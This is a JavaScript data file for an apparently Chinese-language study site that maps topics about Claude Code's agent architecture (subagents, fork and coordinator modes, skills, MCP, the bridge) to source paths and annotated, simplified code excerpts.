  // ...进程隔离 + 超时执行（command 钩子在独立子进程，超时按错误处理、非阻塞）
}`
            },
            {
                path: "src/utils/hooks.ts", line: "executeHooksOutsideREPL",
                role: "REPL 外执行路径（通知/会话结束等）：同样受信任与超时约束，但只 logForDebugging 错误，不向模型暴露系统消息。",
                symbols: ["executeHooksOutsideREPL", "shouldAllowManagedHooksOnly"]
            },
            {
                path: "src/schemas/hooks.ts", line: "HttpHookSchema.allowedEnvVars",
                role: "HTTP 钩子的最小权限：只有显式列入 allowedEnvVars 的环境变量才会在请求头里被插值，其余 $VAR 留空。",
                symbols: ["HttpHookSchema", "allowedEnvVars"]
            }
        ]
    }
};

// ==================== 模块七 · 子智能体与协调（multiagent）====================
// 知识点 key 与 data.js 的 multiagent.topics 一致：
//   agent-tool / builtin-agents / fork-mode / agent-isolation /
//   coordinator-arch / worker-allocation / coordinator-vs-fork
window.SOURCE_MAP.multiagent = {
    "agent-tool": {
        note: "AgentTool 让父 Agent「调用另一个 Agent」：派发子任务，子 Agent 独立跑完，最后摘要回灌父级。",
        files: [
            {
                path: "src/tools/AgentTool/AgentTool.tsx", line: "AgentTool / baseInputSchema",
                role: "工具入口：buildTool 注册 AGENT_TOOL_NAME，输入含 description/prompt/subagent_type/run_in_background，call() 组装工具池跑子 Agent。",
                symbols: ["AgentTool", "baseInputSchema", "AGENT_TOOL_NAME", "assembleToolPool"],
                loc: "src/tools/AgentTool/AgentTool.tsx · 输入 schema 与工具定义（真实源码节选）",
                snippet: `// 来源: src/tools/AgentTool/AgentTool.tsx
// 基础输入 schema（不含多智能体参数）
const baseInputSchema = lazySchema(() => z.object({
  description: z.string().describe('A short (3-5 word) description of the task'),
  prompt: z.string().describe('The task for the agent to perform'),
  subagent_type: z.string().optional().describe('The type of specialized agent to use for this task'),
  model: z.enum(['sonnet', 'opus', 'haiku']).optional(),
  run_in_background: z.boolean().optional().describe('Set to true to run this agent in the background.'),
}))

export const AgentTool = buildTool({
  name: AGENT_TOOL_NAME,
  searchHint: 'delegate work to a subagent',
  async description() { return 'Launch a new agent' },
  get inputSchema() { return inputSchema() },
  async call({ prompt, subagent_type, description, run_in_background, ... }) {
    // 缺省 subagent_type 时默认 general-purpose（或在 fork 实验开启时走 fork 路径）
    const effectiveType = subagent_type ?? (isForkSubagentEnabled() ? undefined : GENERAL_PURPOSE_AGENT.agentType)
    // ...assembleToolPool 组装工具池 -> 跑子 Agent -> finalizeAgentTool 收集摘要
  },
})`
            },
            {
                path: "src/tools/AgentTool/agentToolUtils.ts", line: "finalizeAgentTool",
                role: "结果回灌：取子 Agent 最后一条 assistant 文本作为「摘要」，并统计 totalToolUseCount / totalTokens 上报父级。",
                symbols: ["finalizeAgentTool", "getLastAssistantMessage", "countToolUses"],
                loc: "src/tools/AgentTool/agentToolUtils.ts · finalizeAgentTool（真实源码节选）",
                snippet: `// 来源: src/tools/AgentTool/agentToolUtils.ts
export function finalizeAgentTool(agentMessages, agentId, metadata) {
  const lastAssistantMessage = getLastAssistantMessage(agentMessages)
  if (lastAssistantMessage === undefined) throw new Error('No assistant messages found')
  const totalTokens = getTokenCountFromUsage(lastAssistantMessage.message.usage)
  const totalToolUseCount = countToolUses(agentMessages)   // 子 Agent 期间总工具调用数
  logEvent('tengu_agent_tool_completed', { /* ...遥测 */ })
  return {
    agentId, content,                  // content = 最后一条 assistant 的文本块（即摘要）
    totalDurationMs: Date.now() - startTime,
    totalTokens, totalToolUseCount,
    usage: lastAssistantMessage.message.usage,
  }
}`
            }
        ]
    },
    "builtin-agents": {
        note: "getBuiltInAgents 按环境/特性门控返回可用内置 Agent：通用执行 + 探索 + 规划 + 验证四种工作模式。",
        files: [
            {
                path: "src/tools/AgentTool/builtInAgents.ts", line: "getBuiltInAgents",
                role: "内置 Agent 工厂：Coordinator 模式改用 worker；否则返回 general-purpose，按 feature gate 追加 Explore/Plan、Verification。",
                symbols: ["getBuiltInAgents", "GENERAL_PURPOSE_AGENT", "EXPLORE_AGENT", "PLAN_AGENT", "VERIFICATION_AGENT", "areExplorePlanAgentsEnabled"],
                loc: "src/tools/AgentTool/builtInAgents.ts · getBuiltInAgents（真实源码节选）",
                snippet: `// 来源: src/tools/AgentTool/builtInAgents.ts
export function getBuiltInAgents() {
  // Coordinator 模式下改用 worker 智能体（懒加载避免循环依赖）
  if (feature('COORDINATOR_MODE') && isEnvTruthy(process.env.CLAUDE_CODE_COORDINATOR_MODE)) {
    const { getCoordinatorAgents } = require('../../coordinator/workerAgent.js')
    return getCoordinatorAgents()
  }
  const agents = [GENERAL_PURPOSE_AGENT, STATUSLINE_SETUP_AGENT]  // 万能执行 tools:['*']
  if (areExplorePlanAgentsEnabled()) {
    agents.push(EXPLORE_AGENT, PLAN_AGENT)        // 只读探索 + 结构化规划
  }
  if (feature('VERIFICATION_AGENT') && getFeatureValue_CACHED_MAY_BE_STALE('tengu_hive_evidence', false)) {
    agents.push(VERIFICATION_AGENT)               // 对抗性验证（红色 UI、后台运行）
  }
  return agents
}`
            },
            {
                path: "src/tools/AgentTool/built-in/exploreAgent.ts",
                role: "四种工作模式之一（探索）：只读搜索专家的具体 AgentDefinition；规划/通用/验证分别在同目录其它文件。",
                symbols: ["EXPLORE_AGENT"]
            }
        ]
    },
    "fork-mode": {
        note: "Fork：缺省 subagent_type 时触发，子 Agent 继承父已渲染系统提示与完整工具池，请求前缀字节一致以命中 prompt cache。",
        files: [
            {
                path: "src/tools/AgentTool/forkSubagent.ts", line: "FORK_AGENT / isForkSubagentEnabled",
                role: "合成 Fork 智能体定义：tools:['*'] 拿父工具池、model:'inherit' 复用父缓存、getSystemPrompt 返回空（改用父已渲染字节）。",
                symbols: ["FORK_AGENT", "FORK_SUBAGENT_TYPE", "isForkSubagentEnabled"],
                loc: "src/tools/AgentTool/forkSubagent.ts · FORK_AGENT（真实源码节选）",
                snippet: `// 来源: src/tools/AgentTool/forkSubagent.ts
export const FORK_SUBAGENT_TYPE = 'fork'
export const FORK_AGENT = {
  agentType: FORK_SUBAGENT_TYPE,
  tools: ['*'],              // useExactTools：直接拿父工具池，保证字节一致（缓存键匹配）
  maxTurns: 200,
  model: 'inherit',          // 同模型才能复用父缓存
  permissionMode: 'bubble',  // 权限提示冒泡回父终端
  source: 'built-in',
  getSystemPrompt: () => '', // 不重建！改用父已渲染的 systemPrompt 字节（renderedSystemPrompt）
}
// 与 Coordinator 互斥：协调器已有自己的委派模型
export function isForkSubagentEnabled() {
  if (feature('FORK_SUBAGENT')) {
    if (isCoordinatorMode()) return false
    if (getIsNonInteractiveSession()) return false
    return true
  }
  return false
}`
            },
            {
                path: "src/tools/AgentTool/forkSubagent.ts", line: "buildForkedMessages / isInForkChild",
                role: "缓存命中与递归防护：所有 Fork 子 agent 用统一占位 tool_result 构造字节一致前缀，只末尾 directive 不同；isInForkChild 扫描边界标签拒绝二次 fork。",
                symbols: ["buildForkedMessages", "isInForkChild", "FORK_BOILERPLATE_TAG", "FORK_PLACEHOLDER_RESULT"],
                loc: "src/tools/AgentTool/forkSubagent.ts · 缓存安全与递归防护（真实源码节选）",
                snippet: `// 来源: src/tools/AgentTool/forkSubagent.ts
// 所有 fork 子进程必须产出字节一致的 API 请求前缀，才能共享 prompt cache
const FORK_PLACEHOLDER_RESULT = 'Fork started — processing in background'

export function buildForkedMessages(directive, assistantMessage) {
  const toolUseBlocks = assistantMessage.message.content.filter(b => b.type === 'tool_use')
  // 每个 tool_use 配一个完全相同的占位 tool_result —— 所有子 agent 一致
  // 只有最后的 directive 文本不同 -> 最大化缓存命中面积
}

// 递归 Fork 防护：fork 子进程为缓存保留了 Agent 工具，故在调用时检测边界标签拒绝再 fork
export function isInForkChild(messages) {
  return messages.some(m => m.type === 'user' &&
    m.message.content.some(b => b.type === 'text' && b.text.includes('<' + FORK_BOILERPLATE_TAG + '>')))
}`
            }
        ]
    },
    "agent-isolation": {
        note: "全局禁止列表 + 三层过滤裁剪子 Agent 能力：MCP 始终放行、全局禁止排除、异步 Agent 走更窄白名单。",
        files: [
            {
                path: "src/constants/tools.ts", line: "ALL_AGENT_DISALLOWED_TOOLS / ASYNC_AGENT_ALLOWED_TOOLS",
                role: "能力边界常量：全局禁止列表（禁止子 Agent 再创建 Agent、退出 Plan、向用户提问等）+ 异步 Agent 白名单。",
                symbols: ["ALL_AGENT_DISALLOWED_TOOLS", "ASYNC_AGENT_ALLOWED_TOOLS", "CUSTOM_AGENT_DISALLOWED_TOOLS", "AGENT_TOOL_NAME"],
                loc: "src/constants/tools.ts · 禁止列表与白名单（真实源码节选）",
                snippet: `// 来源: src/constants/tools.ts
export const ALL_AGENT_DISALLOWED_TOOLS = new Set([
  TASK_OUTPUT_TOOL_NAME,        // 防递归取输出
  EXIT_PLAN_MODE_V2_TOOL_NAME,  // Plan mode 仅主线程
  ENTER_PLAN_MODE_TOOL_NAME,
  // 非 ant 用户：禁止子 Agent 再递归创建 Agent
  ...(process.env.USER_TYPE === 'ant' ? [] : [AGENT_TOOL_NAME]),
  ASK_USER_QUESTION_TOOL_NAME,  // 子 Agent 不能向用户提问
  TASK_STOP_TOOL_NAME,          // 需主线程任务状态
])
// 异步（后台）Agent 白名单：进一步收窄到核心工具
export const ASYNC_AGENT_ALLOWED_TOOLS = new Set([
  FILE_READ_TOOL_NAME, WEB_SEARCH_TOOL_NAME, TODO_WRITE_TOOL_NAME, GREP_TOOL_NAME,
  WEB_FETCH_TOOL_NAME, GLOB_TOOL_NAME, ...SHELL_TOOL_NAMES,
  FILE_EDIT_TOOL_NAME, FILE_WRITE_TOOL_NAME, SKILL_TOOL_NAME, /* ... */
])`
            },
            {
                path: "src/tools/AgentTool/agentToolUtils.ts", line: "filterToolsForAgent",
                role: "最终仲裁者：三层过滤 —— MCP 工具始终可用、全局禁止排除、异步 Agent 非白名单则剔除。",
                symbols: ["filterToolsForAgent", "ALL_AGENT_DISALLOWED_TOOLS", "ASYNC_AGENT_ALLOWED_TOOLS"],
                loc: "src/tools/AgentTool/agentToolUtils.ts · filterToolsForAgent（真实源码节选）",
                snippet: `// 来源: src/tools/AgentTool/agentToolUtils.ts
export function filterToolsForAgent({ tools, isBuiltIn, isAsync }) {
  return tools.filter(tool => {
    if (tool.name.startsWith('mcp__')) return true              // 1. MCP 工具对所有 Agent 放行
    if (ALL_AGENT_DISALLOWED_TOOLS.has(tool.name)) return false // 2. 全局禁止排除
    if (!isBuiltIn && CUSTOM_AGENT_DISALLOWED_TOOLS.has(tool.name)) return false
    if (isAsync && !ASYNC_AGENT_ALLOWED_TOOLS.has(tool.name)) return false  // 3. 异步走白名单
    return true
  })
}`
            }
        ]
    },
    "coordinator-arch": {
        note: "Coordinator 模式：协调器只编排不执行，双重门控（编译期 feature + 运行期环境变量）启用，系统提示把身份重写为「编排者」。",
        files: [
            {
                path: "src/coordinator/coordinatorMode.ts", line: "isCoordinatorMode / COORDINATOR_MODE_ALLOWED_TOOLS",
                role: "模式开关与工具裁剪：双重门控启用协调器；协调器只有 4 个编排工具，没有 Read/Write/Edit/Bash 等执行工具。",
                symbols: ["isCoordinatorMode", "COORDINATOR_MODE_ALLOWED_TOOLS", "getCoordinatorSystemPrompt"],
                loc: "src/coordinator/coordinatorMode.ts · 双重门控与协调器工具集（真实源码节选）",
                snippet: `// 来源: src/coordinator/coordinatorMode.ts + src/constants/tools.ts
// 双重门控：编译期 feature gate + 运行期环境变量
export function isCoordinatorMode() {
  if (feature('COORDINATOR_MODE')) {
    return isEnvTruthy(process.env.CLAUDE_CODE_COORDINATOR_MODE)
  }
  return false
}

// 协调器只有 4 个编排工具（来自 constants/tools.ts），无执行工具
export const COORDINATOR_MODE_ALLOWED_TOOLS = new Set([
  AGENT_TOOL_NAME,            // 生成 Worker 并派任务
  TASK_STOP_TOOL_NAME,        // 停止跑偏的 Worker
  SEND_MESSAGE_TOOL_NAME,     // 向 Worker 发后续消息
  SYNTHETIC_OUTPUT_TOOL_NAME, // 结构化输出
])`
            },
            {
                path: "src/coordinator/coordinatorMode.ts", line: "getCoordinatorSystemPrompt",
                role: "身份重写：把主线程定位为 coordinator —— 直接回答简单问题、复杂任务派 Worker，Worker 结果是内部信号（task-notification）而非对话方。",
                symbols: ["getCoordinatorSystemPrompt"],
                loc: "src/coordinator/coordinatorMode.ts · 协调器系统提示（真实源码节选）",
                snippet: `// 来源: src/coordinator/coordinatorMode.ts
export function getCoordinatorSystemPrompt() {
  return 'You are Claude Code, an AI assistant that orchestrates ' +
  'software engineering tasks across multiple workers.\\n' +
  '## 1. Your Role —— 你是 coordinator：\\n' +
  '- 直接回答简单问题，能不用工具就自己答\\n' +
  '- 指挥 Worker 研究 / 实现 / 验证代码变更\\n' +
  '- 不要用一个 Worker 去检查另一个 Worker\\n' +
  '- Worker 结果以 <task-notification> 回流，是内部信号、不是对话方，绝不致谢或当成用户'
  // Worker 结果以 user-role 消息携带 <task-notification> XML 返回（含 status/summary/result/usage）
}`
            }
        ]
    },
    "worker-allocation": {
        note: "Worker 工具集按模式裁剪（剔除协调器专属内部工具）；SendMessage 支持四种寻址；Scratchpad 作为免权限的跨 Worker 共享目录。",
        files: [
            {
                path: "src/coordinator/coordinatorMode.ts", line: "INTERNAL_WORKER_TOOLS / getCoordinatorUserContext",
                role: "Worker 工具分配：从 ASYNC_AGENT_ALLOWED_TOOLS 中剔除内部工具得到 Worker 可用集；提供 Scratchpad 免权限共享目录。",
                symbols: ["INTERNAL_WORKER_TOOLS", "getCoordinatorUserContext", "isScratchpadGateEnabled"],
                loc: "src/coordinator/coordinatorMode.ts · Worker 工具集与 Scratchpad（真实源码节选）",
                snippet: `// 来源: src/coordinator/coordinatorMode.ts
const INTERNAL_WORKER_TOOLS = new Set([
  TEAM_CREATE_TOOL_NAME, TEAM_DELETE_TOOL_NAME,
  SEND_MESSAGE_TOOL_NAME, SYNTHETIC_OUTPUT_TOOL_NAME,   // Worker「不该看到」的协调器专属工具
])

export function getCoordinatorUserContext(mcpClients, scratchpadDir) {
  if (!isCoordinatorMode()) return {}
  // Simple 模式只给 Bash/Read/Edit；否则给全白名单减去内部工具
  const workerTools = Array.from(ASYNC_AGENT_ALLOWED_TOOLS)
    .filter(name => !INTERNAL_WORKER_TOOLS.has(name)).sort().join(', ')
  let content = 'Workers have access to: ' + workerTools
  // Scratchpad：免权限提示的跨 Worker 共享目录，存放持久中间产物
  if (scratchpadDir && isScratchpadGateEnabled()) {
    content += '\\nScratchpad directory: ' + scratchpadDir + ' — durable cross-worker knowledge'
  }
  return { /* workerToolsContext */ }
}`
            },
            {
                path: "src/tools/SendMessageTool/SendMessageTool.ts", line: "inputSchema.to / handleBroadcast",
                role: "Worker 间通信寻址：to 字段支持「队友名 / * 广播 / uds:本地 socket / bridge:远程会话」四种寻址，配 mailbox 收发。",
                symbols: ["SendMessageTool", "SEND_MESSAGE_TOOL_NAME", "handleMessage", "handleBroadcast"],
                loc: "src/tools/SendMessageTool/SendMessageTool.ts · 四种寻址（真实源码节选）",
                snippet: `// 来源: src/tools/SendMessageTool/SendMessageTool.ts
const inputSchema = lazySchema(() => z.object({
  to: z.string().describe(
    // 四种寻址方式：
    'Recipient: teammate name, "*" for broadcast, ' +     // 点对点 / 广播
    '"uds:<socket-path>" for a local peer, ' +            // 同机另一个 CLI 会话（ListPeers 发现）
    '"bridge:<session-id>" for a Remote Control peer'),   // 跨机远程会话（Remote Control）
  summary: z.string(),
}))
export const SendMessageTool = buildTool({
  name: SEND_MESSAGE_TOOL_NAME,
  searchHint: 'send messages to agent teammates (swarm protocol)',
  async call(input, context) {
    if (input.to === '*') return handleBroadcast(input.message, input.summary, context)  // 广播
    return handleMessage(input.to, input.message, input.summary, context)                // 点对点
  },
})`
            }
        ]
    },
    "coordinator-vs-fork": {
        note: "Fork 适合同质并行（继承同上下文分叉），Coordinator 适合异质编排（中央调度长流程）；两者互斥，Worker 失败按状态分级恢复。",
        files: [
            {
                path: "src/tools/AgentTool/forkSubagent.ts", line: "isForkSubagentEnabled",
                role: "模式互斥点：Coordinator 激活时 Fork 自动禁用 —— 体现「同质分叉」与「中央编排」是两套并行模型，不叠加。",
                symbols: ["isForkSubagentEnabled", "isCoordinatorMode"],
                loc: "src/tools/AgentTool/forkSubagent.ts · 模式互斥（真实源码节选）",
                snippet: `// 来源: src/tools/AgentTool/forkSubagent.ts
// Fork 与 Coordinator 互斥 —— 协调器已拥有编排角色与自己的委派模型
export function isForkSubagentEnabled() {
  if (feature('FORK_SUBAGENT')) {
    if (isCoordinatorMode()) return false          // 协调器在跑 -> Fork 禁用
    if (getIsNonInteractiveSession()) return false
    return true
  }
  return false
}
// 对比：Fork = 去中心化对等并行、继承完整父上下文、字节级共享缓存、适合独立并行调查；
//      Coordinator = 中心化协调者-工作者、Worker 只看分配任务、不共享缓存前缀、适合多步长流程`
            },
            {
                path: "src/coordinator/coordinatorMode.ts", line: "getCoordinatorSystemPrompt (task-notification)",
                role: "故障恢复依据：Worker 结果/失败以 <task-notification> 的 status（completed/failed/killed）回流，协调器据此重试、补全或上报失败。",
                symbols: ["getCoordinatorSystemPrompt", "SEND_MESSAGE_TOOL_NAME", "TASK_STOP_TOOL_NAME"]
            }
        ]
    }
};

/**
 * 源码透视映射 SOURCE_MAP —— 第三批分片：模块八(mcp) / 模块九(engineering) / 模块十(workbench)
 *
 * 结构同 sourcemap.js（见模块一 paradigm 范例）：
 *   window.SOURCE_MAP[模块key][知识点key] = { note?, files:[{ path, line?, role, symbols[], loc?, snippet? }] }
 *
 * 路径与符号忠实于 claude-code-analysis-main/src 反编译源码（已逐一用文件检索核对真实存在）。
 * 模块十(workbench)的代码示例出自《claude-code-book》第 15 章「亲手搭建 Agent Harness」，
 *   其 files 指向 Claude Code 真实源码里的「参照实现」——即书中每一步的最小实现，
 *   在生产源码中对应哪个文件 / 符号。role 中标注「书第15章某步 ↔ 真实源码文件」。
 * 注：本文件假定 sourcemap.js 先行加载（已 window.SOURCE_MAP = window.SOURCE_MAP || {}）。
 */

// ==================== 模块八 · 技能与 MCP（mcp）====================
window.SOURCE_MAP.mcp = {
    "skill-arch": {
        note: "技能 = 介于工具与插件之间的扩展层：Markdown 零代码声明 + TS 代码注册内建技能，统一编译为 Command。",
        files: [
            {
                path: "src/skills/bundledSkills.ts",
                role: "TS 层「内建技能」注册中心：registerBundledSkill 把定义编译为统一的 Command 对象（source:'bundled'），内部注册表保存，getBundledSkills 取用。",
                symbols: ["registerBundledSkill()", "BundledSkillDefinition", "getBundledSkills()", "bundledSkills"],
                loc: "src/skills/bundledSkills.ts · registerBundledSkill（真实源码节选，已精简）",
                snippet: `// 来源: src/skills/bundledSkills.ts —— TS 层注册内建技能
const bundledSkills: Command[] = []                // 内部注册表
export function registerBundledSkill(definition: BundledSkillDefinition): void {
  const command: Command = {
    type: 'prompt',
    name: definition.name,
    description: definition.description,
    allowedTools: definition.allowedTools ?? [],         // 默认空数组
    disableModelInvocation: definition.disableModelInvocation ?? false,
    userInvocable: definition.userInvocable ?? true,
    source: 'bundled', loadedFrom: 'bundled',
    getPromptForCommand,                                 // 延迟生成 prompt
  }
  bundledSkills.push(command)                            // 注入注册表
}
export function getBundledSkills(): Command[] { return [...bundledSkills] }`
            },
            {
                path: "src/skills/loadSkillsDir.ts",
                role: "Markdown 层入口：从文件系统的 SKILL.md 发现并编译为 Command，与 TS 内建技能殊途同归。",
                symbols: ["loadSkillsFromSkillsDir()", "createSkillCommand()"]
            }
        ]
    },
    "skill-format": {
        note: "一个 SKILL.md = frontmatter 元数据 + 正文 prompt 模板；解析 frontmatter、提取条件激活 paths。",
        files: [
            {
                path: "src/skills/loadSkillsDir.ts",
                role: "SKILL.md 格式解析：parseSkillFrontmatterFields 读取 name/description/allowed-tools/model 等元数据，parseSkillPaths 解析条件技能的 paths，createSkillCommand 组装为 Command。",
                symbols: ["parseSkillFrontmatterFields()", "parseSkillPaths()", "createSkillCommand()", "parseHooksFromFrontmatter()"]
            },
            {
                path: "src/skills/bundledSkills.ts",
                role: "BundledSkillDefinition 类型即 frontmatter 字段的代码镜像：whenToUse/argumentHint/allowedTools/context('inline'|'fork')/files 一一对应。",
                symbols: ["BundledSkillDefinition", "whenToUse", "argumentHint", "context"]
            }
        ]
    },
    "skill-loading": {
        note: "分层加载：管理策略 → 用户 → 项目（向上爬）→ 额外目录 → 旧版命令，并行加载后按真实路径去重。",
        files: [
            {
                path: "src/skills/loadSkillsDir.ts",
                role: "分层发现与注册的核心：getSkillsPath 解析各层目录，loadSkillsFromSkillsDir 并行加载各来源，discoverSkillDirsForPaths/activateConditionalSkillsForPaths 处理条件技能动态激活。",
                symbols: ["loadSkillsFromSkillsDir()", "getSkillsPath()", "discoverSkillDirsForPaths()", "activateConditionalSkillsForPaths()", "clearSkillCaches()"],
                loc: "src/skills/loadSkillsDir.ts · 分层加载（忠实机制说明）",
                snippet: `// 来源: src/skills/loadSkillsDir.ts —— 分层加载与条件激活（精简）
// 各层目录：managed(策略) / user(用户) / project(项目，向上爬到 home) / --add-dir / 旧版 commands
// loadSkillsFromSkillsDir(dir, source) 对单个目录读取 SKILL.md 并编译为 Command
// 多来源并行加载后合并，按文件真实身份去重（防软链 / 重叠目录重复加载）
function isSkillFile(filePath: string): boolean { /* 仅匹配 .../SKILL.md */ }
// 条件技能：frontmatter 的 paths 命中编辑文件时，运行时动态激活
activateConditionalSkillsForPaths(changedPaths)   // 改到匹配文件 -> 注入技能`
            }
        ]
    },
    "plugin-system": {
        note: "插件 = 带生命周期的工具包：把相关 工具+技能+钩子+MCP 配置 打包成可分发单元。",
        files: [
            {
                path: "src/types/plugin.ts",
                role: "插件清单与类型契约：定义插件目录结构对应的数据形状（name/version/commands/agents/skills/hooks/mcpServers）。",
                symbols: ["PluginManifest", "PluginConfig"]
            },
            {
                path: "src/plugins/builtinPlugins.ts",
                role: "内建插件定义：用 {name}@builtin 标识，声明 skills/hooks/mcpServers/isAvailable/defaultEnabled，可在 /plugin UI 启停。",
                symbols: ["BuiltinPluginDefinition", "builtinPlugins"]
            }
        ]
    },
    "mcp-arch": {
        note: "MCP = AI 世界的 USB-C：标准化外部工具协议、多种传输、连接状态机，断了自动重连。",
        files: [
            {
                path: "src/services/mcp/client.ts",
                role: "连接建立核心：按 serverRef.type 选择传输（stdio/sse/http/ws…），建立 MCP Client 连接，用 memoize 保证同配置只建一次。",
                symbols: ["connectToServer()", "Client", "StdioClientTransport", "SSEClientTransport"],
                loc: "src/services/mcp/client.ts · connectToServer（忠实机制）",
                snippet: `// 来源: src/services/mcp/client.ts —— 按传输类型建立连接（精简）
export const connectToServer = memoize(async (name, serverRef) => {
  let transport
  if (serverRef.type === 'sse')   transport = new SSEClientTransport(serverRef.url, { authProvider })
  else if (serverRef.type === 'ws' || serverRef.type === 'ws-ide')
                                  transport = new WebSocketTransport(serverRef.url)
  else if (serverRef.type === 'http')
                                  transport = new StreamableHTTPClientTransport(serverRef.url)
  else                            transport = new StdioClientTransport({ command, args, env }) // 本地进程
  const client = new Client({ name: 'claude-code' })
  await client.connect(transport)
  return { client, transport }
})
// 连接状态机：disconnected -> connecting -> connected -> failed -> reconnecting（指数退避）
// 仅 connected 状态的工具才进入工具池 —— 可用性是动态的`
            },
            {
                path: "src/services/mcp/useManageMCPConnections.ts",
                role: "连接生命周期管理（React 侧）：维护多服务器的连接状态、触发重连，把 connected 工具暴露给工具池。",
                symbols: ["useManageMCPConnections()"]
            },
            {
                path: "src/services/mcp/types.ts",
                role: "MCP 类型契约：服务器配置 / 连接状态 / 传输方式枚举的类型定义。",
                symbols: ["McpServerConfig", "McpServerType"]
            }
        ]
    },
    "mcp-integration": {
        note: "三段命名 mcp__server__tool 把外部工具融入内部工具系统，对主循环透明。",
        files: [
            {
                path: "src/services/mcp/mcpStringUtils.ts",
                role: "三段式命名的纯字符串工具：buildMcpToolName 拼全限定名、mcpInfoFromString 反解析、getToolNameForPermissionCheck 供权限匹配，避免跨 server 同名冲突。",
                symbols: ["buildMcpToolName()", "mcpInfoFromString()", "getMcpPrefix()", "getToolNameForPermissionCheck()"],
                loc: "src/services/mcp/mcpStringUtils.ts · 三段命名（真实源码节选）",
                snippet: `// 来源: src/services/mcp/mcpStringUtils.ts —— 三段式命名（真实源码）
export function getMcpPrefix(serverName: string): string {
  return 'mcp__' + normalizeNameForMCP(serverName) + '__'
}
export function buildMcpToolName(serverName: string, toolName: string): string {
  return getMcpPrefix(serverName) + normalizeNameForMCP(toolName)   // mcp__github__create_issue
}
// 反解析：mcp__serverName__toolName -> { serverName, toolName }
export function mcpInfoFromString(toolString: string) {
  const [mcpPart, serverName, ...toolNameParts] = toolString.split('__')
  if (mcpPart !== 'mcp' || !serverName) return null
  return { serverName, toolName: toolNameParts.length ? toolNameParts.join('__') : undefined }
}
// 权限匹配用全限定名，避免 deny 'Write' 误伤同显示名的 MCP 工具
export function getToolNameForPermissionCheck(tool) {
  return tool.mcpInfo ? buildMcpToolName(tool.mcpInfo.serverName, tool.mcpInfo.toolName) : tool.name
}`
            },
            {
                path: "src/services/mcp/normalization.ts",
                role: "映射阶段的 Unicode/名称清理：normalizeNameForMCP 对不可信外部工具名做规范化，避免非法字符与冲突。",
                symbols: ["normalizeNameForMCP()"]
            }
        ]
    },
    "mcp-security": {
        note: "外部工具不可信 → 多层防御：配置作用域 / 服务器审批 / 工具白名单 / 权限名匹配。",
        files: [
            {
                path: "src/services/mcpServerApproval.tsx",
                role: "服务器审批闸门：连接前拦截，让用户审批新发现的 MCP 服务器（安全左移）。",
                symbols: ["MCPServerApproval"]
            },
            {
                path: "src/services/mcp/channelPermissions.ts",
                role: "通道权限的多条件过滤：filterPermissionRelayClients 要求 connected + 在 --channels 白名单 + 显式声明双 capability，三者缺一不可，防止通道意外成为审批面。",
                symbols: ["filterPermissionRelayClients()", "isChannelPermissionRelayEnabled()", "PERMISSION_REPLY_RE"],
                loc: "src/services/mcp/channelPermissions.ts · filterPermissionRelayClients（真实源码节选）",
                snippet: `// 来源: src/services/mcp/channelPermissions.ts —— 权限中继客户端过滤（真实源码）
// 三条件 ALL required：connected + 在 allowlist + 同时声明两个 capability
export function filterPermissionRelayClients(clients, isInAllowlist) {
  return clients.filter(c =>
    c.type === 'connected' &&
    isInAllowlist(c.name) &&
    c.capabilities?.experimental?.['claude/channel'] !== undefined &&
    c.capabilities?.experimental?.['claude/channel/permission'] !== undefined,
  )
}
// 默认关闭的运行时开关：GrowthBook 门控，可不发版即翻开
export function isChannelPermissionRelayEnabled() {
  return getFeatureValue_CACHED_MAY_BE_STALE('tengu_harbor_permissions', false)
}`
            },
            {
                path: "src/services/mcp/config.ts",
                role: "配置作用域：多层级（enterprise/managed/project/user/local/dynamic）MCP 服务器配置的解析与合并，硬约束层不可被低层覆盖。",
                symbols: ["loadMcpServerConfigs()", "McpServerConfig"]
            }
        ]
    },
    "bridge-system": {
        note: "Bridge = Agent 与外部世界（IDE / claude.ai）的通用语言：出站单向推送，入站需多重过滤。",
        files: [
            {
                path: "src/bridge/replBridge.ts",
                role: "Bridge 主控：建立 REPL 与外部的双向会话桥，编排出站推送与入站消息路由。",
                symbols: ["initReplBridge()", "ReplBridge"]
            },
            {
                path: "src/bridge/inboundMessages.ts",
                role: "入站流处理：对外部传入的 permission-response / control-request / user-message 分类路由，做回声过滤与重投递去重（环形 UUID 集合）。",
                symbols: ["routeInboundMessage()", "handleInboundMessage()"],
                loc: "src/bridge/inboundMessages.ts · 入站路由（忠实机制）",
                snippet: `// 来源: src/bridge/inboundMessages.ts —— 入站消息三重过滤（精简）
function routeInboundMessage(msg) {
  switch (msg.kind) {
    case 'permission-response':            // 第1重：权限响应（IDE 点允许/拒绝）
      return routeToPermissionPipeline(msg)
    case 'control-request':                // 第2重：控制请求（需开启远程控制）
      if (isOutboundOnly && msg.subtype !== 'initialize')
        return reject('需本地启用 Remote Control')
      return handleServerControlRequest(msg)
    case 'user-message':                   // 第3重：用户消息
      if (sentAsOutbound(msg.uuid)) return drop()   // 回声过滤
      if (seen.has(msg.uuid))       return drop()   // 重投递去重
      return deliverToCLI(msg)
  }
}`
            },
            {
                path: "src/bridge/replBridgeTransport.ts",
                role: "传输层抽象（策略模式）：定义 ReplBridgeTransport 接口，v1 HybridTransport(WS读+HTTP写) / v2 SSE 读 + CCR 写 可替换。",
                symbols: ["ReplBridgeTransport"]
            },
            {
                path: "src/cli/transports/SSETransport.ts",
                role: "v2 入站读通道实现：SSE 长连接接收增量，配合序列号延续与心跳。",
                symbols: ["SSETransport"]
            }
        ]
    }
};

// ==================== 模块九 · 工程实践（engineering）====================
window.SOURCE_MAP.engineering = {
    "query-engine": {
        note: "QueryEngine 拥有「查询生命周期 + 会话状态」，REPL 与无头 SDK 共用同一条经验证路径。",
        files: [
            {
                path: "src/QueryEngine.ts",
                role: "查询生命周期管理者：持有消息历史 / 中止控制 / 权限拒绝记录 / 用量统计 / 文件缓存等会话状态，submitMessage 每次启动一个新 turn 并跨 turn 保持状态。",
                symbols: ["QueryEngine", "submitMessage()", "mutableMessages", "permissionDenials", "totalUsage"],
                loc: "src/QueryEngine.ts · QueryEngine（真实源码节选，已精简）",
                snippet: `// 来源: src/QueryEngine.ts —— 查询生命周期 + 会话状态（精简）
export class QueryEngine {
  private mutableMessages: Message[]                // 消息历史（跨 turn 持久）
  private abortController: AbortController           // 中止控制
  private permissionDenials: SDKPermissionDenial[]  // 权限拒绝记录
  private totalUsage: NonNullableUsage              // 用量统计
  private readFileState: FileStateCache             // 文件状态缓存

  async *submitMessage(prompt): AsyncGenerator<SDKMessage> {
    const systemPrompt = await fetchSystemPromptParts(...)
    yield buildSystemInitMessage({ tools, model, agents })   // 先发 init
    for await (const message of query({ messages, systemPrompt, ... })) {
